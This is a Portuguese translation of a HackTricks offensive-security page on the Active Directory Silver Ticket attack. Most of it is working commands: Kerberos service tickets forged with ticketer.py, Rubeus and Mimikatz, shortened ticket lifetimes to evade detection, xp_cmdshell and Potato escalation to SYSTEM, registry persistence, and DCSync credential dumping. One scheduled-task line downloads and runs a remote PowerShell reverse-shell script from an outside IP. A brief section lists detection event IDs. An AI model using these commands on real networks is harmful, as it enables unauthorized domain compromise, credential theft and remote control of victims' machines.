# <span class="translation-source-anchor" id="silver-ticket"></span>Ticket Prateado

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="silver-ticket-1"></span>Ticket Prateado

O ataque de **Ticket Prateado** envolve a exploração de tíquetes de serviço em ambientes do Active Directory (AD). Esse método depende da **obtenção do hash NTLM de uma conta de serviço**, como uma conta de computador, para forjar um tíquete do Serviço de Concessão de Tíquetes (TGS). Com esse tíquete forjado, um invasor pode acessar serviços específicos na rede, **personificando qualquer usuário**, normalmente com o objetivo de obter privilégios administrativos. Ressalta-se que o uso de chaves AES para forjar tíquetes é mais seguro e menos detectável.<sup>[[1]](#references)[[2]](#references)</sup>

> [!WARNING]
> Os tíquetes prateados são menos detectáveis do que os tíquetes dourados porque exigem apenas o **hash da conta de serviço**, e não o da conta krbtgt. No entanto, eles se limitam ao serviço específico que visam. Além disso, basta roubar a senha de um usuário.
Além disso, se você comprometer a **senha de uma conta com um SPN** , poderá usá-la para criar um tíquete prateado que personifique qualquer usuário nesse serviço.

### <span class="translation-source-anchor" id="modern-kerberos-changes-aes-only-domains"></span>Mudanças modernas no Kerberos (domínios somente AES)

- As atualizações do Windows a partir de **8 de novembro de 2022 (KB5021131)** definem os tíquetes de serviço para usar **chaves de sessão AES** por padrão, quando possível, e estão eliminando gradualmente o RC4. Espera-se que o RC4 venha **desabilitado por padrão nos controladores de domínio até meados de 2026**; portanto, depender de hashes NTLM/RC4 para tíquetes prateados está cada vez mais sujeito a falhas com `KRB_AP_ERR_MODIFIED`. Sempre extraia as **chaves AES** (`aes256-cts-hmac-sha1-96` / `aes128-cts-hmac-sha1-96`) da conta de serviço visada.<sup>[[5]](#references)</sup>
- Se o `msDS-SupportedEncryptionTypes` da conta de serviço estiver restrito a AES, você deverá forjar usando `/aes256` ou `-aesKey`; o RC4 (`/rc4` ou `-nthash`) não funcionará, mesmo que você tenha o hash NTLM.<sup>[[6]](#references)</sup>
- As contas gMSA/de computador mudam a cada 30 dias; extraia a **chave AES atual** do LSASS, Secretsdump/NTDS ou DCsync antes de forjar.
- OPSEC: a duração padrão dos tíquetes nas ferramentas costuma ser de **10 anos**; defina durações realistas (por exemplo, `-duration 600` minutos) para evitar a detecção por durações anormais.<sup>[[6]](#references)</sup>

Para criar tíquetes, são usadas ferramentas diferentes conforme o sistema operacional:

### <span class="translation-source-anchor" id="on-linux"></span>No Linux

```bash
# Forge with AES instead of RC4 (supports gMSA/machine accounts)
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn <SERVICE_PRINCIPAL_NAME> <USER>
# or read key directly from a keytab (useful when only keytab is obtained)
python ticketer.py -keytab service.keytab -spn <SPN> -domain <DOMAIN> -domain-sid <DOMAIN_SID> <USER>

# shorten validity for stealth
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn cifs/<HOST_FQDN> -duration 480 <USER>

export KRB5CCNAME=/root/impacket-examples/<TICKET_NAME>.ccache
python psexec.py <DOMAIN>/<USER>@<TARGET> -k -no-pass
```

### <span class="translation-source-anchor" id="on-windows"></span>No Windows

```bash
# Using Rubeus to request a service ticket and inject (works when you already have a TGT)
# /ldap option is used to get domain data automatically
rubeus.exe asktgs /user:<USER> [/aes256:<HASH> /aes128:<HASH> /rc4:<HASH>] \
  /domain:<DOMAIN> /ldap /service:cifs/<TARGET_FQDN> /ptt /nowrap /printcmd

# Forging the ticket directly with Mimikatz (silver ticket => /service + /target)
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /aes256:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"
# RC4 still works only if the DC and service accept RC4
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /rc4:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"

# Inject an already forged kirbi
mimikatz.exe "kerberos::ptt <TICKET_FILE>"
.\Rubeus.exe ptt /ticket:<TICKET_FILE>

# Obtain a shell
.\PsExec.exe -accepteula \\<TARGET> cmd
```

O serviço CIFS é destacado como um alvo comum para acessar o sistema de arquivos da vítima, mas outros serviços, como HOST e RPCSS, também podem ser explorados para executar tarefas e consultas WMI.

### <span class="translation-source-anchor" id="example-mssql-service-mssqlsvc--potato-to-system"></span>Exemplo: serviço MSSQL (MSSQLSvc) + Potato para SYSTEM

Se você tiver o hash NTLM (ou a chave AES) da conta proprietária de um **SPN de serviço SQL registrado e exato**, um tíquete de serviço forjado poderá ser aceito por esse serviço. A classe do serviço e o nome do host no tíquete devem corresponder ao SPN real; não presuma que todas as instalações usam `MSSQLSvc/`. A identidade declarada também deve estar associada a um login do SQL com as permissões necessárias para habilitar e executar `xp_cmdshell`. Os comandos `xp_cmdshell` bem-sucedidos são executados com a identidade do processo do serviço SQL (ou de um proxy configurado para usuários que não são sysadmin). Inspecione esse **token de processo** para verificar se `SeImpersonatePrivilege` está habilitado antes de considerar um caminho Potato separado; uma configuração de serviço ou um SPN, por si só, não comprova isso.<sup>[[4]](#references)</sup>

```bash
# Forge a silver ticket for MSSQLSvc (AES example)
python ticketer.py -aesKey <SQLSVC_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn MSSQLSvc/<host.fqdn>:1433 administrator
export KRB5CCNAME=$PWD/administrator.ccache

# Connect to SQL using Kerberos and run commands via xp_cmdshell
impacket-mssqlclient -k -no-pass <DOMAIN>/administrator@<host.fqdn>:1433 \
  -q "EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami'"
```

- Se o contexto resultante tiver SeImpersonatePrivilege (o que costuma ocorrer com contas de serviço), use uma variante Potato para obter SYSTEM:

```bash
# On the target host (via xp_cmdshell or interactive), run e.g. PrintSpoofer/GodPotato
PrintSpoofer.exe -c "cmd /c whoami"
# or
GodPotato -cmd "cmd /c whoami"
```

Mais detalhes sobre como explorar o MSSQL e habilitar xp_cmdshell:

{{#ref}}
abusing-ad-mssql.md
{{#endref}}

Visão geral das técnicas Potato:

{{#ref}}
../windows-local-privilege-escalation/roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="available-services"></span>Serviços disponíveis

| Tipo de serviço                               | Tickets Silver para serviços                                                     |
| ------------------------------------------ | -------------------------------------------------------------------------- |
| WMI                                        | <p>HOST</p><p>RPCSS</p>                                                    |
| Acesso remoto do PowerShell                        | <p>HOST</p><p>HTTP</p><p>Dependendo do sistema operacional, também:</p><p>WSMAN</p><p>RPCSS</p> |
| WinRM                                      | <p>HOST</p><p>HTTP</p><p>Em alguns casos, você pode simplesmente solicitar: WINRM</p> |
| Tarefas agendadas                            | HOST                                                                       |
| Compartilhamento de arquivos do Windows, também psexec            | CIFS                                                                       |
| Operações LDAP, incluindo DCSync           | LDAP                                                                       |
| Ferramentas de Administração de Servidores Remotos do Windows | <p>RPCSS</p><p>LDAP</p><p>CIFS</p>                                         |
| Tickets Golden                             | krbtgt                                                                     |

Usando **Rubeus** , você pode **solicitar todos** esses tickets usando o parâmetro:

- `/altservice:host,RPCSS,http,wsman,cifs,ldap,krbtgt,winrm`

### <span class="translation-source-anchor" id="silver-tickets-event-ids"></span>IDs de evento de tickets Silver

- 4624: Logon de conta
- 4634: Logoff de conta
- 4672: Logon de administrador
- **A ausência de 4768/4769 anteriores no DC** para o mesmo cliente/serviço é um indicador comum de que um TGS forjado está sendo apresentado diretamente ao serviço.
- Uma duração anormalmente longa do ticket ou um tipo de criptografia inesperado (RC4 quando o domínio impõe AES) também se destacam nos dados 4769/4624.

## <span class="translation-source-anchor" id="persistence"></span>Persistência

Para evitar que as máquinas troquem suas senhas a cada 30 dias, defina `HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\DisablePasswordChange = 1` ou você pode definir `HKLM\SYSTEM\CurrentControlSet\Services\NetLogon\Parameters\MaximumPasswordAge` para um valor maior que 30 dias, a fim de indicar o período de rotação em que a senha das máquinas deve ser trocada.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="abusing-service-tickets"></span>Abuso de tickets de serviço

Nos exemplos a seguir, vamos imaginar que o ticket foi obtido se passando pela conta de administrador.

### CIFS

Com esse ticket, você poderá acessar as pastas `C$` e `ADMIN$` via **SMB** (se estiverem expostas) e copiar arquivos para uma parte do sistema de arquivos remoto fazendo algo como:

```bash
dir \\vulnerable.computer\C$
dir \\vulnerable.computer\ADMIN$
copy afile.txt \\vulnerable.computer\C$\Windows\Temp
```

Você também poderá obter um shell no host ou executar comandos arbitrários usando **psexec**:


{{#ref}}
../lateral-movement/psexec-and-winexec.md
{{#endref}}

### <span class="translation-source-anchor" id="host"></span>ANFITRIÃO

Com essa permissão, você pode criar tarefas agendadas em computadores remotos e executar comandos arbitrários:

```bash
#Check you have permissions to use schtasks over a remote server
schtasks /S some.vuln.pc
#Create scheduled task, first for exe execution, second for powershell reverse shell download
schtasks /create /S some.vuln.pc /SC weekly /RU "NT Authority\System" /TN "SomeTaskName" /TR "C:\path\to\executable.exe"
schtasks /create /S some.vuln.pc /SC Weekly /RU "NT Authority\SYSTEM" /TN "SomeTaskName" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1''')'"
#Check it was successfully created
schtasks /query /S some.vuln.pc
#Run created schtask now
schtasks /Run /S mcorp-dc.moneycorp.local /TN "SomeTaskName"
```

### <span class="translation-source-anchor" id="host--rpcss"></span>ANFITRIÃO + RPCSS

Com esses tickets, você pode **executar WMI no sistema da vítima**:

```bash
#Check you have enough privileges
Invoke-WmiMethod -class win32_operatingsystem -ComputerName remote.computer.local
#Execute code
Invoke-WmiMethod win32_process -ComputerName $Computer -name create -argumentlist "$RunCommand"

#You can also use wmic
wmic remote.computer.local list full /format:list
```

Encontre **mais informações sobre wmiexec** na página a seguir:


{{#ref}}
../lateral-movement/wmiexec.md
{{#endref}}

### <span class="translation-source-anchor" id="host--wsman-winrm"></span>COMPUTADOR + WSMAN (WINRM)

Com acesso winrm a um computador, você pode **acessá-lo** e até obter um PowerShell:

```bash
New-PSSession -Name PSC -ComputerName the.computer.name; Enter-PSSession PSC
```

Consulte a página a seguir para saber **mais formas de se conectar a um host remoto usando winrm**:


{{#ref}}
../lateral-movement/winrm.md
{{#endref}}

> [!WARNING]
> Observe que o **winrm precisa estar ativo e escutando** no computador remoto para que você possa acessá-lo.

### LDAP

Com esse privilégio, você pode despejar o banco de dados do DC usando **DCSync**:

```
mimikatz(commandline) # lsadump::dcsync /dc:pcdc.domain.local /domain:domain.local /user:krbtgt
```

**Saiba mais sobre o DCSync** na página a seguir:


{{#ref}}
dcsync.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Kerberos: tíquetes Silver - ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-silver-tickets)
- [2] [Kerberos (II): Como atacar o Kerberos? - Tarlogic](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [3] [Processo de senha da conta de máquina - Microsoft Tech Community](https://techcommunity.microsoft.com/blog/askds/machine-account-password-process/396027)
- [4] [HTB Sendai – 0xdf: Silver Ticket + caminho Potato](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [5] [KB5021131: fortalecimento do Kerberos e descontinuação do RC4](https://support.microsoft.com/en-us/topic/kb5021131-how-to-manage-the-kerberos-protocol-changes-related-to-cve-2022-37966-fd837ac3-cdec-4e76-a6ec-86e67501407d)
- [6] [Opções atuais do ticketer.py do Impacket (AES/keytab/duração)](https://kb.offsec.nl/tools/framework/impacket/ticketer-py/)

{{#include ../../banners/hacktricks-training.md}}
